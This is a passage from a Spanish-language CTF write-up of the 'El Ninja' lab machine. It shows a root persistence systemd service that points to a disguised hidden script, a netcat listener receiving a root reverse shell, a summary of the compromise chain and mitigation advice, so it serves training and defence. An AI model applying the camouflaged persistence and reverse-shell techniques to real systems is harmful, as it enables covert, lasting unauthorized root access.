root@TheHackersLabs-ElNinja:~# <span class="cmd">systemctl start lab-elninja-persistence.service</span>
root@TheHackersLabs-ElNinja:~# <span class="cmd">systemctl status lab-elninja-persistence.service</span>
<span class="hl-green">● lab-elninja-persistence.service - Lab persistence PoC (El Ninja CTF - laboratorio autorizado)</span>
     Loaded: loaded (/etc/systemd/system/lab-elninja-persistence.service; enabled; preset: enabled)
     Active: active (running)
</pre>

**Desglose de parámetros:**

- `ExecStart=/usr/local/bin/.sys-healthcheck`: apunta a un script oculto (prefijo `.`) con nombre camuflado como una comprobación de salud del sistema, en lugar de invocar directamente `bash -i` — reduce la visibilidad del payload real ante una inspección superficial del fichero `.service`.
- `Restart=always` / `RestartSec=30`: reinicia el servicio automáticamente si el proceso termina, espaciando los reintentos 30 segundos.
- `User=root`: fija explícitamente el usuario de ejecución, evitando depender de que systemd herede el contexto del proceso que crea la unidad.
- `WantedBy=multi-user.target`: integra el servicio en el target estándar de arranque multiusuario.

Verificación desde la máquina atacante:

<pre class="term-log">
<span class="cmd">$ nc -lvnp 4444</span>
listening on [any] 4444 ...
<span class="hl-green">connect to [10.0.2.3] from (UNKNOWN) [10.0.2.5] 49138</span>
bash: no se puede establecer el grupo de proceso de terminal (1627): Función ioctl no apropiada para el dispositivo
bash: no hay control de trabajos en este shell
root@TheHackersLabs-ElNinja:/# <span class="cmd">id &amp;&amp; whoami</span>
<span class="hl-green">uid=0(root) gid=0(root) grupos=0(root)</span>
root
</pre>

Los avisos de "grupo de proceso de terminal" y "sin control de trabajos" son, de nuevo, habituales en shells no interactivas obtenidas por reverse shell al carecer de TTY asignado; no afectan a la funcionalidad de la sesión root obtenida.

## Conclusión

La cadena de compromiso de El Ninja se sostiene sobre tres fallos que, por separado, ya serían críticos: PostgreSQL expuesto con autenticación `trust` (equivalente a sin autenticación) y roles superusuario que habilitan RCE directa vía `COPY ... TO/FROM PROGRAM`, un secreto de aplicación en `/opt/db.php` legible por cualquier usuario del sistema, y una regla `sudo` sobre `nginx` sin restricción del fichero de configuración, que permite tanto lectura como escritura arbitraria una vez controlado el contexto de ejecución del worker. A ello se suma, ya en fase de post-explotación, la ausencia de controles que impidan a un proceso con privilegios de root crear unidades systemd o entradas de cron arbitrarias, lo que convierte cualquier obtención puntual de root en persistencia indefinida si no se audita el sistema tras el incidente.

## Recomendaciones de mitigación

**PostgreSQL en trust:** forzar `scram-sha-256` en `pg_hba.conf` para todas las conexiones remotas y restringir el rango de IPs permitidas por línea de host, evitando el método `trust` fuera de `localhost`, tal como advierte la [documentación oficial de PostgreSQL sobre autenticación trust](https://www.postgresql.org/docs/current/auth-trust.html). Revisar que ningún rol con atributo `Superusuario` sea alcanzable sin credencial, dado que habilita RCE directa vía `COPY ... TO/FROM PROGRAM`.

**Exposición de secretos en el filesystem:** retirar permisos de lectura global (`644`) sobre ficheros de configuración con credenciales embebidas, aplicando `640` con propietario de servicio dedicado, y migrar las credenciales a variables de entorno o un gestor de secretos fuera del árbol de la aplicación. Incorporar una revisión de permisos de ficheros sensibles como paso posterior a cada despliegue.

**Sudo mal acotado sobre nginx:** sustituir la regla `sudo (root) NOPASSWD: /usr/sbin/nginx` por una que restrinja el argumento `-c` a un fichero de configuración fijo y de confianza, o eliminarla si no existe justificación operativa clara. Cualquier regla `sudo` que permita a un binario especificar su propia configuración habilita en la práctica ejecución de código arbitrario con los privilegios del rol asignado.

**LFI en el endpoint /dashboard:** sanear el parámetro `filename` mediante lista blanca de rutas permitidas o normalización con `os.path.realpath`, comprobando que la ruta resultante permanece dentro de un directorio base autorizado antes de abrir el fichero.

**Persistencia mediante systemd y cron:** monitorizar la creación de unidades en `/etc/systemd/system/` y entradas en `/etc/cron.d/` con reglas de `auditd` (`-w /etc/systemd/system -p wa`, `-w /etc/cron.d -p wa`) o herramientas de integridad como `AIDE`. Corresponde a la técnica [T1053 (Scheduled Task/Job) de MITRE ATT&CK](https://attack.mitre.org/techniques/T1053/), con la sub-técnica [T1053.003 (Cron)](https://attack.mitre.org/techniques/T1053/003/) específica para el vector de persistencia vía cron documentado en este ejercicio.
</content>

## Certificado de máquina completada

![Certificado de finalización — El Ninja (The Hackers Labs)](/images/writeups/El-Ninja/certificado-neotek-el-ninja.png)
